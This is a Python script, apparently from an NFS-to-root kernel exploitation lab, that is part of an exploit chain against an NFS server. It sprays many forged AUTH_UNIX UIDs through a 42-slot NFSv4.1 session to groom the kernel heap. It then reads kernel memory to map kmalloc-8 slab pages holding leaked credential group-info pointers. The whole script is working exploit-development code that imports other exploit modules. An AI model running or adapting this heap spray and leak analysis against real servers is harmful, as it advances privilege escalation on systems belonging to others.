#!/usr/bin/env python3
"""spray N distinct uids through one 42-slot session, then census the
kmalloc-8 pages of the last-slots' cache gis (kcore instrumentation)."""
import os,sys,struct,time
HOST="10.0.3.50"; PORT=2049
os.environ["TF_KC"]="1"; os.environ.setdefault("TF_QUIET","1")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, zf_exploit3 as Z, chain2 as C2
N=int(os.environ.get("SN","512")); BASE=int(os.environ.get("SB","100000"))
K=T.KCX
ch=T._new_chain(); ch.fill96(why="spray")
sid,ca,re=ch.new_slot_session(100,42,"spray")
print("sid",sid.hex(),"cached",ca,"reqs",re,flush=True)
sl=K.sess(sid)
seq={i:1 for i in range(42)}
def pages():
    return {}
t0=time.time(); ok=non=oth=0
for j in range(N):
    i=j%42; uid=BASE+j; q=seq[i]
    try:
        st=ch.cn.sequence(sid,q,0,i,cred=Z.cred_unix(uid,0,()),label="sp")[0]
    except Exception as e:
        non+=1; continue
    if st==Z.E_OK: ok+=1; seq[i]=q+1
    elif st is None: non+=1
    else: oth+=1
print("spray N=%d ok=%d none=%d other=%d dt=%.2f"%(N,ok,non,oth,time.time()-t0),flush=True)
# last 42 slot creds
gis=[]
for i in range(42):
    a=K.q(sl+176+8*i); r=Z.parse_slot_bytes(K.read(a,C2.SLOT_SIZE))
    if r and r["gi"]: gis.append((r["gi"],r["uid"]))
print("slots with gi:",len(gis),flush=True)
def classify(pg):
    raw=K.read(pg,0x1000); hist={}; run=best=0; runstart=None; bestspan=None
    for o in range(0,0x1000,8):
        u,n=struct.unpack_from("<iI",raw,o)
        good=1<=u<=30 and n==0
        k="gi" if good else ("zero" if raw[o:o+8]==b"\0"*8 else "other")
        hist[k]=hist.get(k,0)+1
        if good:
            run+=1
            if run==1: runstart=o
            if run>best: best=run; bestspan=(runstart,o+8)
        else: run=0
    return hist,best,bestspan,raw
pgs={}
for g,u in gis: pgs.setdefault(g&~0xFFF,[]).append((g,u))
print("distinct pages among last-42 gis:",len(pgs),flush=True)
for pg,lst in sorted(pgs.items(),key=lambda kv:-len(kv[1])):
    hist,best,span,raw=classify(pg)
    print("page %#x leaked=%d hist=%s best_run=%d span=%s"%(pg,len(lst),hist,best,span),flush=True)
    # offsets of our leaked gis
    print("   offs:",[hex(g&0xFFF) for g,u in lst][:16],flush=True)
